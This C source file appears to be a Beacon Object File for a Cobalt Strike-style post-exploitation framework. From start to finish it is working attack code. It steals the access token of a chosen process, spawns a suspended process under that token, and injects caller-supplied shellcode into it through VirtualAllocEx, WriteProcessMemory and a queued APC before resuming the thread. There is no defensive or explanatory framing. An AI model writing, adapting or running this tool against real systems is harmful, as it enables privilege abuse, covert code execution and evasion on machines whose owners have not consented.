#include <windows.h>
#include "beacon.h"

DECLSPEC_IMPORT void * __cdecl MSVCRT$memset(void *, int, size_t);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$OpenProcess(DWORD, WINBOOL, DWORD);
DECLSPEC_IMPORT WINBOOL WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT WINBOOL WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$QueueUserAPC(PAPCFUNC, HANDLE, ULONG_PTR);
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$ResumeThread(HANDLE);
DECLSPEC_IMPORT WINBOOL WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, PHANDLE);
DECLSPEC_IMPORT WINBOOL WINAPI ADVAPI32$DuplicateTokenEx(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, int, int, PHANDLE);
DECLSPEC_IMPORT WINBOOL WINAPI ADVAPI32$CreateProcessWithTokenW(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

#define intZeroMemory(addr, size) MSVCRT$memset((addr), 0, size)

void go(char * args, int len) {
    datap parser;
    int pid;
    char * processName;
    unsigned char * shellcode;
    int sc_len;

    BeaconDataParse(&parser, args, len);
    pid = BeaconDataInt(&parser);
    processName = BeaconDataExtract(&parser, NULL);
    shellcode = (unsigned char *)BeaconDataExtract(&parser, &sc_len);

    HANDLE hProcess = NULL;
    HANDLE hToken = NULL;
    HANDLE hDupToken = NULL;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    void * remoteAddr;
    SIZE_T bytesWritten;
    wchar_t wProcessName[260];

    hProcess = KERNEL32$OpenProcess(0x1000, FALSE, pid);
    if (hProcess == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to open process %d", pid);
        return;
    }

    if (!ADVAPI32$OpenProcessToken(hProcess, 0x0002, &hToken)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to open token from PID %d", pid);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    if (!ADVAPI32$DuplicateTokenEx(hToken, 0x02000000, NULL, 2, 1, &hDupToken)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to duplicate token from PID %d", pid);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    intZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    intZeroMemory(&pi, sizeof(pi));

    if (!toWideChar(processName, wProcessName, 260)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to convert process name to wide char");
        KERNEL32$CloseHandle(hDupToken);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    if (!ADVAPI32$CreateProcessWithTokenW(hDupToken, 1, wProcessName, NULL,
            0x08000000 | 0x00000004, NULL, NULL, &si, &pi)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to create process with token");
        KERNEL32$CloseHandle(hDupToken);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Spawned %s at PID %d with token from PID %d",
        processName, pi.dwProcessId, pid);

    remoteAddr = KERNEL32$VirtualAllocEx(pi.hProcess, NULL, (SIZE_T)sc_len,
        MEM_COMMIT, PAGE_EXECUTE_READ);
    if (remoteAddr == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to allocate memory in PID %d", pi.dwProcessId);
        KERNEL32$CloseHandle(pi.hThread);
        KERNEL32$CloseHandle(pi.hProcess);
        KERNEL32$CloseHandle(hDupToken);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    if (!KERNEL32$WriteProcessMemory(pi.hProcess, remoteAddr, (LPCVOID)shellcode,
            (SIZE_T)sc_len, &bytesWritten)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to write shellcode to PID %d", pi.dwProcessId);
        KERNEL32$CloseHandle(pi.hThread);
        KERNEL32$CloseHandle(pi.hProcess);
        KERNEL32$CloseHandle(hDupToken);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    if (!KERNEL32$QueueUserAPC((PAPCFUNC)remoteAddr, pi.hThread, (ULONG_PTR)NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to queue APC in PID %d", pi.dwProcessId);
        KERNEL32$CloseHandle(pi.hThread);
        KERNEL32$CloseHandle(pi.hProcess);
        KERNEL32$CloseHandle(hDupToken);
        KERNEL32$CloseHandle(hToken);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    KERNEL32$ResumeThread(pi.hThread);

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] Injected %d bytes and resumed thread in PID %d",
        sc_len, pi.dwProcessId);

    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
    KERNEL32$CloseHandle(hDupToken);
    KERNEL32$CloseHandle(hToken);
    KERNEL32$CloseHandle(hProcess);
}
